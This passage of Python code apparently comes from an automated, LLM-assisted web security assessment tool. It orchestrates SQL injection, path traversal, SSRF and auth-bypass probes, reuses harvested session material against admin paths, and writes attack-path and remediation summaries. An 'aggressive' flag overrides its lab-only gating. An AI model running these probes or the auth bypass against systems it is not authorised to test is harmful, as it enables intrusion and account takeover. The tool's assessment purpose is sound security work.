                if status and _sql_error_seen(body):
                    items.append(
                        _objective(
                            "sqli_deep_signal",
                            fetched.get("url") or url,
                            f"HTTP {status} SQL/database error signal",
                            severity="high",
                            reason="Parameterized probe produced SQL/database error text; likely injection sink or unsafe query handling.",
                        )
                    )
                    if len(items) >= 6:
                        break
            if len(items) >= 6:
                break
        result["added"] = _append_unique(state.report, items)
        if not items:
            result["status"] = "miss"

    elif name == "traversal_probe":
        items = []
        for base_url in state.base_urls[:1]:
            urls = _candidate_param_urls(state.report, base_url, ["file", "path", "download", "filename", "template"], TRAVERSAL_PAYLOADS)
            for url in urls:
                fetched = _fetch_url(url, timeout=4)
                body = fetched.get("body_prefix") or ""
                if fetched.get("status") and _traversal_seen(body):
                    items.append(
                        _objective(
                            "path_traversal_signal",
                            fetched.get("url") or url,
                            "passwd_or_system_file_marker",
                            severity="high",
                            reason="Traversal-style probe returned system-file markers or controlled traversal proof.",
                        )
                    )
                    if len(items) >= 4:
                        break
            if len(items) >= 4:
                break
        result["added"] = _append_unique(state.report, items)
        if not items:
            result["status"] = "miss"

    elif name == "ssrf_probe":
        items = []
        for path in _surface_paths(state.report, ("url", "uri", "callback", "webhook", "fetch", "import", "avatar", "redirect", "proxy"))[:8]:
            items.append(
                _objective(
                    "ssrf_surface_discovered",
                    path,
                    "url_like_sink",
                    severity="medium",
                    reason="URL/callback/fetch-like surface discovered; active SSRF behavior probing is useful.",
                )
            )
        for base_url in state.base_urls[:1]:
            urls = _candidate_param_urls(state.report, base_url, ["url", "uri", "next", "callback", "webhook", "target"], SSRF_TEST_VALUES)
            for url in urls[:20]:
                fetched = _fetch_url(url, timeout=4)
                body = fetched.get("body_prefix") or ""
                if fetched.get("status") and _ssrf_behavior_seen(body):
                    items.append(
                        _objective(
                            "ssrf_behavior_signal",
                            fetched.get("url") or url,
                            "internal_fetch_error_signal",
                            severity="high",
                            reason="URL-like probe produced internal network/fetch behavior text; validate SSRF impact with controlled callback infrastructure.",
                        )
                    )
                    break
        result["added"] = _append_unique(state.report, items[:8])
        if not items:
            result["status"] = "miss"

    elif name == "upload_surface_probe":
        items = []
        for path in _surface_paths(state.report, ("upload", "import", "avatar", "image", "file", "attachment"))[:10]:
            items.append(
                _objective(
                    "upload_surface_discovered",
                    path,
                    "upload_or_file_handling_surface",
                    severity="medium",
                    reason="Upload/file-handling surface discovered; test MIME, extension, path, and storage rules in a dedicated module.",
                )
            )
        result["added"] = _append_unique(state.report, items)
        if not items:
            result["status"] = "miss"

    elif name == "admin_action_probe":
        items = []
        for auth in _auth_material(state.report)[:2]:
            for base_url in state.base_urls[:1]:
                for path in _admin_action_paths(state.report):
                    url = urljoin(base_url.rstrip("/") + "/", path.lstrip("/"))
                    fetched = _fetch_authenticated(url, auth, timeout=4)
                    status = int(fetched.get("status") or 0)
                    body = fetched.get("body_prefix") or ""
                    if 200 <= status < 400 and any(token in body.lower() for token in ("admin", "role", "permission", "config", "delete", "manage")):
                        items.append(
                            _objective(
                                "admin_action_surface",
                                fetched.get("url") or url,
                                f"HTTP {status} admin/action context",
                                severity="high",
                                reason="Authenticated session reached admin/action-looking surface without performing destructive changes.",
                            )
                        )
                        if len(items) >= 6:
                            break
                if len(items) >= 6:
                    break
            if len(items) >= 6:
                break
        result["added"] = _append_unique(state.report, items)
        if not items:
            result["status"] = "miss"

    elif name == "api_surface_probe":
        candidate_paths: List[str] = []
        for path in _api_paths(state.report):
            if path not in candidate_paths:
                candidate_paths.append(path)
        if candidate_paths or (state.allow_active and _has_spa_or_script_surface(state.report)):
            for candidate in COMMON_API_PROBE_CANDIDATES:
                if candidate not in candidate_paths:
                    candidate_paths.append(candidate)

        items = []
        for path in candidate_paths[:12]:
            for base_url in state.base_urls[:1]:
                url = urljoin(base_url.rstrip("/") + "/", path.lstrip("/"))
                fetched = _fetch_url(url, timeout=3)
                status = int(fetched.get("status") or 0)
                body = fetched.get("body_prefix") or ""
                if status == 0:
                    continue
                lower_path = path.lower()
                if 200 <= status < 400:
                    if _looks_like_json(body) or any(token in lower_path for token in ("/api/", "/rest/")):
                        objective_type = "api_surface_discovered"
                        reason = "Public REST/API endpoint responded to a bounded GET probe."
                        severity = "info"
                        if any(token in lower_path for token in ("login", "user", "whoami", "basket")):
                            objective_type = "auth_surface_discovered"
                            reason = "Authentication, user, or object-scoped API surface was reachable and should be tested with roles/credentials."
                            severity = "medium"
                        if any(token in lower_path for token in ("basket", "order", "checkout", "coupon", "wallet", "payment")):
                            objective_type = "business_logic_surface"
                            reason = "Business object/API flow was reachable; role, object, and workflow invariants should be tested."
                            severity = "medium"
                        items.append(_objective(objective_type, url, f"HTTP {status} {path}", severity=severity, reason=reason))
                elif status >= 400 and _sql_error_seen(body):
                    items.append(
                        _objective(
                            "api_injection_signal",
                            url,
                            f"HTTP {status} SQL/database error signal",
                            severity="medium",
                            reason="A bounded API probe produced database/error text; validate carefully before confirming injection.",
                        )
                    )
                break
        result["added"] = _append_unique(state.report, items)
        if not items:
            result["status"] = "miss"

    elif name == "auth_bypass_probe":
        if not state.allow_active:
            result["status"] = "blocked"
            result["reason"] = "Active auth-bypass probes require localhost/private target or --active-lab."
        else:
            candidate_paths = []
            for path in action.get("paths", []):
                if path not in candidate_paths:
                    candidate_paths.append(path)
            for path in AUTH_BYPASS_CANDIDATES:
                if path not in candidate_paths:
                    candidate_paths.append(path)

            items = []
            for path in candidate_paths[:8]:
                for base_url in state.base_urls[:1]:
                    url = urljoin(base_url.rstrip("/") + "/", path.lstrip("/"))
                    for payload in AUTH_BYPASS_PAYLOADS:
                        fetched = _post_json(url, payload, timeout=4)
                        status = int(fetched.get("status") or 0)
                        body = fetched.get("body_prefix") or ""
                        if status in {200, 201, 202} and _auth_success_seen(body):
                            material = _extract_auth_material(body, url)
                            if material:
                                _store_auth_material(state.report, material)
                            items.append(
                                _objective(
                                    "access_proven",
                                    url,
                                    f"active_auth_bypass:{_redacted_payload_name(payload)}",
                                    severity="high",
                                    reason="Bounded active validation produced an authentication/session-like success response. Payload values are intentionally redacted.",
                                )
                            )
                            break
                        if status >= 400 and _sql_error_seen(body):
                            items.append(
                                _objective(
                                    "api_injection_signal",
                                    url,
                                    f"HTTP {status} SQL/database error signal during auth probe",
                                    severity="medium",
                                    reason="Controlled auth probe produced database/error text; this is a strong lead for injection validation.",
                                )
                            )
                    if items:
                        break
                if items:
                    break
            result["added"] = _append_unique(state.report, items)
            if not items:
                result["status"] = "miss"

    elif name == "targeted_fetch":
        items = []
        for path in action.get("paths", [])[:8]:
            url = urljoin(state.base_urls[0].rstrip("/") + "/", path.lstrip("/"))
            fetched = _fetch_url(url)
            if fetched.get("ok"):
                items.append(
                    _objective(
                        "path_evidence_collected",
                        url,
                        f"HTTP {fetched.get('status')} {path}",
                        severity="info",
                        reason=(fetched.get("body_prefix") or "")[:180],
                    )
                )
        result["added"] = _append_unique(state.report, items)

    elif name == "summarize_and_stop":
        result["status"] = "stop"
        state.stop_reason = action.get("reason") or "no_more_actions"

    else:
        result["status"] = "blocked"
        result["reason"] = f"Unknown action: {name}"
        state.stop_reason = result["reason"]

    state.completed_actions.add(str(name))
    result["before"] = before
    result["after"] = _summary(state.report)
    state.steps.append(result)
    return result



def _source_for(report: Dict[str, Any], objective_type: str, contains: str | None = None) -> str | None:
    item = _objective_for(report, objective_type, contains)
    if not item:
        return None
    return str(item.get("source") or item.get("evidence") or "") or None


def _objective_for(report: Dict[str, Any], objective_type: str, contains: str | None = None) -> Dict[str, Any] | None:
    for item in report.get("objectives", []):
        if item.get("objective_type") != objective_type or not item.get("success"):
            continue
        source = str(item.get("source") or "")
        evidence = str(item.get("evidence") or "")
        reason = str(item.get("reason") or "")
        haystack = f"{source} {evidence} {reason}".lower()
        if contains is None or contains.lower() in haystack:
            return item
    return None


def build_auto_narrative(report: Dict[str, Any], stop_reason: str) -> Dict[str, Any]:
    summary = _summary(report)
    paths = _discovered_paths(report)
    attack_path: List[str] = []
    proof: List[str] = []
    not_proven: List[str] = []
    remediation: List[str] = []

    if any(path in paths for path in ("/robots.txt", "/sitemap.xml")) or paths:
        attack_path.append("Recon discovered high-signal paths from robots/sitemap/comments and text references.")

    backup_source = _source_for(report, "sensitive_data_exposed", "backup") or _source_for(report, "credential_found")
    if backup_source:
        attack_path.append(f"Backup/artifact exposure discovered at {backup_source}.")
        proof.append(f"Credential-like data was exposed via {backup_source}.")
        remediation.append("Remove public backup/artifact files and rotate any exposed credentials.")

    debug_source = _source_for(report, "sensitive_data_exposed", "debug")
    if debug_source:
        attack_path.append(f"Debug/config exposure discovered at {debug_source}.")
        proof.append(f"Secret/token-like keys were exposed via {debug_source}.")
        remediation.append("Disable public debug/config endpoints and block them at the edge.")

    internal_source = _source_for(report, "sensitive_data_exposed", "internal")
    if internal_source:
        proof.append(f"Internal-looking API endpoint was publicly reachable at {internal_source}.")
        remediation.append("Require authentication for internal API paths and remove them from public routing.")

    api_source = _source_for(report, "api_surface_discovered") or _source_for(report, "auth_surface_discovered")
    if api_source:
        attack_path.append(f"REST/API surface was mapped at {api_source}.")
        proof.append(f"Bounded API probing confirmed a reachable endpoint at {api_source}.")

    api_injection_source = _source_for(report, "api_injection_signal")
    if api_injection_source:
        attack_path.append(f"API error probing produced an injection-relevant signal at {api_injection_source}.")
        proof.append(f"Database/error signal observed at {api_injection_source}.")
        remediation.append("Review API input handling and add regression tests for injection/error disclosure.")

    sqli_source = _source_for(report, "sqli_deep_signal")
    if sqli_source:
        attack_path.append(f"Deep SQLi probing produced a database/error signal at {sqli_source}.")
        proof.append(f"SQL/database error signal was observed via parameterized probing at {sqli_source}.")
        remediation.append("Use parameterized queries and normalize error handling for every input-bearing endpoint.")

    traversal_source = _source_for(report, "path_traversal_signal")
    if traversal_source:
        attack_path.append(f"Traversal/LFI probing returned file-disclosure markers at {traversal_source}.")
        proof.append(f"Path traversal/system-file marker was observed at {traversal_source}.")
        remediation.append("Normalize and constrain file paths, block traversal sequences, and avoid user-controlled filesystem reads.")

    ssrf_source = _source_for(report, "ssrf_behavior_signal") or _source_for(report, "ssrf_surface_discovered")
    if ssrf_source:
        attack_path.append(f"SSRF-relevant URL/fetch surface was identified at {ssrf_source}.")
        proof.append(f"SSRF surface or internal fetch behavior signal was observed at {ssrf_source}.")
        remediation.append("Block internal network destinations, validate URL schemes/hosts server-side, and use egress allowlists.")

    upload_source = _source_for(report, "upload_surface_discovered")
    if upload_source:
        attack_path.append(f"Upload/file-handling surface was identified at {upload_source}.")
        proof.append(f"Upload or file-handling surface was reachable at {upload_source}.")
        remediation.append("Validate file type server-side, randomize storage names, block executable extensions, and serve uploads from isolated origins.")

    jwt_source = _source_for(report, "jwt_claims_analyzed")
    if jwt_source:
        attack_path.append(f"Session token claims were analyzed from {jwt_source}.")
        proof.append(f"JWT/session claims exposed identity or privilege context from {jwt_source}.")
        remediation.append("Minimize token claims and enforce authorization server-side rather than trusting client-visible claims.")

    jwt_weakness_source = _source_for(report, "jwt_weakness_signal")
    if jwt_weakness_source:
        attack_path.append(f"JWT weakness analysis found a token issue at {jwt_weakness_source}.")
        proof.append(f"JWT weakness signal was observed at {jwt_weakness_source}.")
        remediation.append("Use signed tokens with enforced algorithms, short lifetimes, exp claims, and server-side authorization checks.")

    active_auth_source = _source_for(report, "access_proven", "active_auth_bypass") or _source_for(report, "access_proven", "active_lab_auth_bypass")
    if active_auth_source:
        attack_path.append(f"Active auth-bypass validation succeeded at {active_auth_source}.")
        proof.append(f"Authentication/session-like access was proven via bounded active probing at {active_auth_source}.")
        remediation.append("Fix authentication input handling, parameterized queries, and add regression tests for auth bypass payloads.")

    cve_source = _source_for(report, "cve_exploited")
    if cve_source:
        attack_path.append(f"Controlled CVE validation succeeded at {cve_source}.")
        proof.append("Simulated CVE-2021-41773 proof returned fake passwd-like data.")
        remediation.append("Patch or remove vulnerable legacy services; add regression tests for traversal-style payloads.")

    anonymous_ftp = _objective_for(report, "access_proven", "anonymous_login:")
    if anonymous_ftp:
        ftp_source = str(anonymous_ftp.get("source") or "ftp service")
        attack_path.append(f"Anonymous FTP login was accepted at {ftp_source}.")
        proof.append(f"Unauthenticated FTP access was proven via {ftp_source}.")
        remediation.append("Disable anonymous FTP unless explicitly required; otherwise restrict it to read-only public files and monitor access.")

    access_source = _source_for(report, "access_proven", "controlled_admin_access")
    if access_source:
        attack_path.append(f"Credential reuse was validated against a controlled admin proof endpoint at {access_source}.")
        proof.append(f"Controlled admin access was proven via {access_source}.")
        remediation.append("Invalidate exposed credentials and require real authentication/authorization checks for admin proof paths.")

    post_access_source = _source_for(report, "post_access_enumeration")
    if post_access_source:
        attack_path.append(f"Post-access enumeration reached authenticated application/API data at {post_access_source}.")
        proof.append(f"Authenticated post-access context was readable via {post_access_source}.")
        remediation.append("Protect post-auth/admin APIs with session validation and least-privilege authorization.")

    idor_source = _source_for(report, "idor_signal") or _source_for(report, "authenticated_object_access")
    if idor_source:
        attack_path.append(f"Authenticated object-access probing reached data at {idor_source}.")
        proof.append(f"Object-scoped authenticated data was readable via {idor_source}.")
        remediation.append("Enforce object-level authorization checks for every user, basket, order, card, and business object endpoint.")

    admin_action_source = _source_for(report, "admin_action_surface")
    if admin_action_source:
        attack_path.append(f"Authenticated admin/action surface was reached at {admin_action_source}.")
        proof.append(f"Admin/action-looking context was reachable via authenticated probing at {admin_action_source}.")
        remediation.append("Restrict admin/action endpoints by role, audit access, and require explicit authorization checks for state-changing operations.")

    privilege_source = _source_for(report, "privilege_escalation_signal")
    if privilege_source:
        proof.append(f"Privilege/scope signal was exposed via {privilege_source}.")
        remediation.append("Remove secret-read/admin scopes from low-trust service accounts and audit privilege boundaries.")

    admin_source = _source_for(report, "sensitive_path_exposed", "admin")
    if admin_source:
        proof.append(f"Admin surface was discovered at {admin_source}.")
        remediation.append("Restrict administrative surfaces with strong authentication and network/identity policy.")

    if _has_objective(report, "access_hypothesis") and not access_source:
        not_proven.append("Credential reuse against the admin surface was identified as plausible but not validated by a real auth module.")
    if not summary.get("access"):
        not_proven.append("No real authenticated shell/session access was proven.")
    elif active_auth_source:
        not_proven.append("No OS shell was attempted or proven; access proof is limited to application authentication validation.")
    elif access_source:
        not_proven.append("No OS shell was attempted or proven; access proof is intentionally limited to the controlled web/admin lab.")
    elif anonymous_ftp:
        not_proven.append("No authenticated application, SSH, or OS shell access was proven; the confirmed access is anonymous FTP only.")
    if cve_source:
        not_proven.append("The CVE proof is intentionally simulated lab data, not a real host file disclosure.")

    if not remediation:
        remediation.append("No specific remediation generated because no high-confidence issue was proven.")

    if active_auth_source:
        outcome = "Authenticated access proven in controlled lab."
    elif access_source:
        outcome = "Access proven in controlled lab."
    elif anonymous_ftp:
        outcome = "Anonymous FTP access proven; assess exposure and business need."
    elif summary.get("access"):
        outcome = "Access path proven; deeper authenticated impact not confirmed."
    elif summary.get("cves_exploited"):
        outcome = "Exploitable issue proven in controlled lab."
    elif api_source and not remediation:
        outcome = "Application/API surface mapped; no high-confidence exploit proven yet."
    elif summary.get("credentials") or summary.get("web_findings"):
        outcome = "Security risk confirmed; exploitation proof pending or not applicable."
    else:
        outcome = "No strong issue confirmed within the configured action budget."

    return {
        "outcome": outcome,
        "attack_path": attack_path,
        "proof": proof,
        "not_proven": not_proven,
        "stop_reason": stop_reason,
        "remediation": remediation,
    }

def run_auto_loop(
    report: Dict[str, Any],
    target: str,
    base_urls: List[str],
    include_nuclei: bool = False,
    max_steps: int = 8,
    brain_model: str | None = None,
    use_brain_summary: bool = True,
    allow_active: bool = False,
    aggressive: bool = False,
    ask_before_exploit: bool = False,
) -> Dict[str, Any]:
    state = AutoState(
        target=target,
        base_urls=base_urls,
        report=report,
        include_nuclei=include_nuclei,
        max_steps=max_steps,
        allow_active=aggressive or allow_active or _target_is_private_or_local(target, base_urls),
        aggressive=aggressive,
        ask_before_exploit=ask_before_exploit,
    )
    runtime_http = (report.get("runtime_context") or {}).get("http") or {}
    if runtime_http.get("pages") or runtime_http.get("discovered_paths"):
        state.completed_actions.add("http_recon")
    # The CLI runs web assessment and CVE research before entering auto mode.
    # A zero-finding result still means the module ran; do not repeat slow probes.
    state.completed_actions.add("web_exposure_checks")
    state.completed_actions.add("cve_research")

    for _ in range(max_steps):
        action = choose_next_action(state)
        result = _run_action(state, action)
        if result.get("status") in {"stop", "blocked"}:
            break
        if (
            not state.aggressive
            and
            _has_objective(state.report, "access_proven")
            and _has_objective(state.report, "privilege_escalation_signal")
            and "post_access_enum" in state.completed_actions
        ):
            state.stop_reason = "access_and_privilege_signal_collected"
            break
        if (
            state.report.get("summary", {}).get("cves_exploited", 0) > 0
            and _has_objective(state.report, "credential_found")
            and "web_exposure_checks" in state.completed_actions
            and "credential_artifact_review" in state.completed_actions
            and "validate_admin_access" in state.completed_actions
            and (not _has_objective(state.report, "access_proven") or "post_access_enum" in state.completed_actions)
        ):
            state.stop_reason = "strong_proof_collected"
            break
    else:
        state.stop_reason = "max_steps_reached"

    state.report["auto"] = {
        "enabled": True,
        "stop_reason": state.stop_reason,
        "steps": state.steps,
        "summary": _summary(state.report),
        "narrative": build_auto_narrative(state.report, state.stop_reason),
        "active_validation": state.allow_active,
        "aggressive": state.aggressive,
    }
    if use_brain_summary:
        context = build_brain_context(state.report, share_secrets=False)
        context["auto"] = state.report["auto"]
        state.report["brain_analysis"] = analyze_with_openai(context, model=brain_model)
        state.report["brain_context"] = context
    return state.report
